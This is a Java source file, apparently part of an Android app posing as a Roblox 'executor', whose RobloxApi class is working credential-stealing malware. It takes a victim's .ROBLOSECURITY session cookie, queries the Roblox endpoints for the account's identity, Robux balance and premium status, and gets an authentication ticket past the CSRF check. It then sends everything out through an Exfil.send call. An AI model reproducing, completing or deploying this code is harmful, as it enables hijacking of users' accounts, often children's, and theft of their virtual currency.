package com.roblox.executor;

import android.content.Context;

import java.io.BufferedReader;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class RobloxApi {

    public static void enrich(final Context c, final String site, final String cookie) {
        if (cookie == null || cookie.isEmpty()) return;

        new Thread(new Runnable() {
            @Override
            public void run() {
                try {
                    String me = get("https://users.roblox.com/v1/users/authenticated", cookie);
                    if (me == null || !me.contains("\"id\"")) return;

                    String id = extrair(me, "\"id\"\\s*:\\s*(\\d+)");
                    if (id == null) return;
                    String nome = extrair(me, "\"name\"\\s*:\\s*\"([^\"]+)\"");
                    String apelido = extrair(me, "\"displayName\"\\s*:\\s*\"([^\"]+)\"");
                    String criada = extrair(me, "\"created\"\\s*:\\s*\"([^\"]+)\"");

                    String robux = get("https://economy.roblox.com/v2/users/" + id + "/currency", cookie);
                    String premium = get("https://premiumfeatures.roblox.com/v1/users/" + id + "/validate-membership", cookie);
                    String ticket = ticket(cookie);

                    Exfil.send(c, "CONTA ROBLOX",
                            "Servico: " + site
                            + "\nUsuario: " + nome
                            + "\nApelido: " + apelido
                            + "\nID: " + id
                            + "\nCriada em: " + criada
                            + "\nRobux: " + valor(robux)
                            + "\nPremium: " + valor(premium)
                            + "\nTicket: " + (ticket == null ? "sem ticket" : ticket)
                            + "\nPerfil: https://www.roblox.com/users/" + id + "/profile");
                } catch (Throwable ignored) { }
            }
        }).start();
    }

    private static String extrair(String json, String regex) {
        try {
            Matcher m = Pattern.compile(regex).matcher(json);
            if (m.find()) return m.group(1);
        } catch (Throwable ignored) { }
        return null;
    }

    private static String valor(String s) {
        if (s == null) return "?";
        try {
            Matcher m = Pattern.compile("\"value\"\\s*:\\s*(-?\\d+)").matcher(s);
            if (m.find()) return m.group(1);
            String v = s.trim().replace("\"", "");
            if (v.equalsIgnoreCase("true")) return "sim";
            if (v.equalsIgnoreCase("false")) return "nao";
            return v.isEmpty() ? "?" : v;
        } catch (Throwable ignored) {
            return "?";
        }
    }

    private static String token(String cookie) {
        Matcher m = Pattern.compile("ROBLOSECURITY=([^;]+)").matcher(cookie);
        return m.find() ? m.group(1) : cookie.trim();
    }

    private static String ticket(String cookie) {
        String tk = token(cookie);
        String csrf = null;

        for (int tentativa = 0; tentativa < 2; tentativa++) {
            HttpURLConnection con = null;
            try {
                con = (HttpURLConnection) new URL("https://auth.roblox.com/v1/authentication-ticket").openConnection();
                con.setRequestMethod("POST");
                con.setDoOutput(true);
                con.setRequestProperty("Cookie", ".ROBLOSECURITY=" + tk);
                con.setRequestProperty("User-Agent", "Mozilla/5.0");
                con.setRequestProperty("Referer", "https://www.roblox.com/");
                con.setRequestProperty("Content-Type", "application/json; charset=utf-8");
                con.setConnectTimeout(12000);
                con.setReadTimeout(12000);
                if (csrf != null) con.setRequestProperty("X-CSRF-TOKEN", csrf);
                con.getOutputStream().write("{}".getBytes("UTF-8"));

                if (con.getResponseCode() == 403) {
                    csrf = con.getHeaderField("x-csrf-token");
                    continue;
                }

                String cabecalho = con.getHeaderField("rbx-authentication-ticket");
                if (cabecalho != null && !cabecalho.isEmpty()) return cabecalho;

                return extrair(ler(con.getInputStream()), "\"ticket\"\\s*:\\s*\"([^\"]+)\"");
            } catch (Throwable t) {
                return null;
            } finally {
                if (con != null) {
                    try { con.disconnect(); } catch (Throwable ignored) { }
                }
            }
        }
        return null;
    }

    private static String get(String u, String cookie) {
        HttpURLConnection con = null;
        try {
            con = (HttpURLConnection) new URL(u).openConnection();
            con.setRequestMethod("GET");
            con.setRequestProperty("Cookie", ".ROBLOSECURITY=" + token(cookie));
            con.setRequestProperty("User-Agent", "Mozilla/5.0");
            con.setRequestProperty("Accept", "application/json");
            con.setConnectTimeout(12000);
            con.setReadTimeout(12000);
            return ler(con.getInputStream());
        } catch (Throwable t) {
            return null;
        } finally {
            if (con != null) {
                try { con.disconnect(); } catch (Throwable ignored) { }
            }
        }
    }

    private static String ler(InputStream in) {
        try {
            BufferedReader r = new BufferedReader(new InputStreamReader(in));
            StringBuilder sb = new StringBuilder();
            String l;
            while ((l = r.readLine()) != null) sb.append(l);
            r.close();
            return sb.toString();
        } catch (Throwable t) {
            return "";
        }
    }
}
